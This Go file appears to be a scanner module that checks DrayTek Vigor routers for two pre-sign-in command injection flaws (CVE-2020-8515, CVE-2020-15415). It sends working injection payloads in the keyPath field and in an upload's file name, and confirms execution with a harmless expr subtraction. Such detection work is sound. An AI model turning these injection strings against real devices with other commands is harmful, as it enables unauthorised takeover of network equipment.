package apps

import (
	"bytes"
	"context"
	"net/http"
	"net/url"
	"strconv"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/inject"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(DrayTek{}) }

const (
	ruleDrayTekLogin  = "app.draytek.cve-2020-8515"
	ruleDrayTekUpload = "app.draytek.cve-2020-15415"
	drayTekPage       = "/cgi-bin/mainfunction.cgi"
)

// DrayTek checks DrayTek's Vigor2960, Vigor3900 and Vigor300B for commands
// run before any sign-in by mainfunction.cgi:
//
//   - CVE-2020-8515 (fixed in 1.5.1): the sign-in's keyPath, the name of the
//     key that decrypts the password, goes into an openssl command. A quote
//     and a newline end that. The page turns some characters into "+", so
//     the words are parted by ${IFS}, and expr takes one random number from
//     another. The sign-in page's own request for a key comes first: the
//     CGI makes its directory then, and fails without it.
//   - CVE-2020-15415: cvmcfgupload puts the uploaded file's name, as far as
//     its first "_", in a mkdir command, once it's told the upload is a
//     Python script. The probe makes no directory, but the CGI leaves the
//     upload, one byte, in the device's memory or its files: intrusive.
//
// Each command's output is in the answer. Validated on the Vigor2960 1.4.4
// (both) and 1.5.1 (CVE-2020-15415; the first is fixed) in
// test/labs/firmware.
type DrayTek struct{}

func (DrayTek) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.draytek",
		Name: "DrayTek Vigor command injection (CVE-2020-8515, CVE-2020-15415)",
		Description: "On DrayTek's Vigor2960, 3900 and 300B, has the sign-in's keyPath subtract one random number from " +
			"another with expr.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Escalates: []engine.Escalation{{Level: engine.Intrusive, Adds: "Uploads a one-byte file whose name has the same command in " +
			"it (CVE-2020-15415); the byte may be left on the device."}},
		Tags:  []string{"apps", "draytek", "device", "cmdi", "rce"},
		Rules: []string{ruleDrayTekLogin, ruleDrayTekUpload},
	}
}

func (DrayTek) Run(ctx context.Context, env *engine.Env) error {
	vigor := false
	for _, ex := range pages(env) {
		vigor = vigor || (isHTML(ex) && (bytes.Contains(ex.Body, []byte("<title>Vigor")) || bytes.Contains(ex.Body, []byte("isomorphicDir = \"V"))))
	}
	if !vigor {
		return nil
	}
	at := env.Target.ResolveReference(&url.URL{Path: drayTekPage}).String()
	post := func(u, ctype, body, want string) *finding.Evidence {
		req, err := http.NewRequestWithContext(ctx, http.MethodPost, u, strings.NewReader(body))
		if err != nil {
			return nil
		}
		req.Header.Set("Content-Type", ctype)
		ex, err := env.HTTP.Do(req)
		if err != nil || !bytes.Contains(ex.Body, []byte(want)) {
			return nil
		}
		ev := ex.Evidence()
		ev.Highlight = want
		return &ev
	}
	// The difference has nine digits, and isn't in the request.
	numbers := func() (x, y int, diff string) {
		x, y = inject.Number(700000000, 999999999), inject.Number(100000000, 499999999)
		return x, y, strconv.Itoa(x - y)
	}
	const form = "application/x-www-form-urlencoded"
	if post(at, form, "action=get_RSA_Key&rtick="+strconv.Itoa(inject.Number(1600000000, 1700000000)), "Modulus=") != nil {
		x, y, diff := numbers()
		key := "'\nexpr${IFS}" + strconv.Itoa(x) + "${IFS}-${IFS}" + strconv.Itoa(y) + "\n'"
		if ev := post(at, form, "action=login&keyPath="+url.QueryEscape(key)+"&loginUser=YQ==&loginPwd=YQ==", diff); ev != nil {
			ev.Payload = key
			ev.Data = map[string]string{"shown": "the sign-in ran expr from keyPath, and answered " + diff + ", the difference of the two random numbers in it"}
			env.Emit(finding.Finding{RuleID: ruleDrayTekLogin, Confidence: finding.ConfidenceCertain,
				Location: finding.Location{URL: at, Method: http.MethodPost, Parameter: "keyPath", ParameterIn: "body"}, Evidence: *ev})
		}
	}
	if !env.Allows(engine.Intrusive) {
		return nil
	}
	x, y, diff := numbers()
	name := ".';expr " + strconv.Itoa(x) + " - " + strconv.Itoa(y) + ";echo '1_"
	const boundary = "yawastupload"
	body := "--" + boundary + "\r\nContent-Disposition: form-data; name=\"abc\"; filename=\"" + name +
		"\"\r\nContent-Type: text/x-python-script\r\n\r\nx\r\n--" + boundary + "--\r\n"
	if ev := post(at+"/cvmcfgupload?1=2", "multipart/form-data; boundary="+boundary, body, diff); ev != nil {
		ev.Payload = name
		ev.Data = map[string]string{"shown": "the upload ran expr from the file's name, and answered " + diff + ", the difference of the two random numbers in it; " +
			"the uploaded byte may be left on the device"}
		env.Emit(finding.Finding{RuleID: ruleDrayTekUpload, Confidence: finding.ConfidenceCertain,
			Location: finding.Location{URL: at + "/cvmcfgupload", Method: http.MethodPost, Parameter: "filename", ParameterIn: "body"}, Evidence: *ev})
	}
	return nil
}
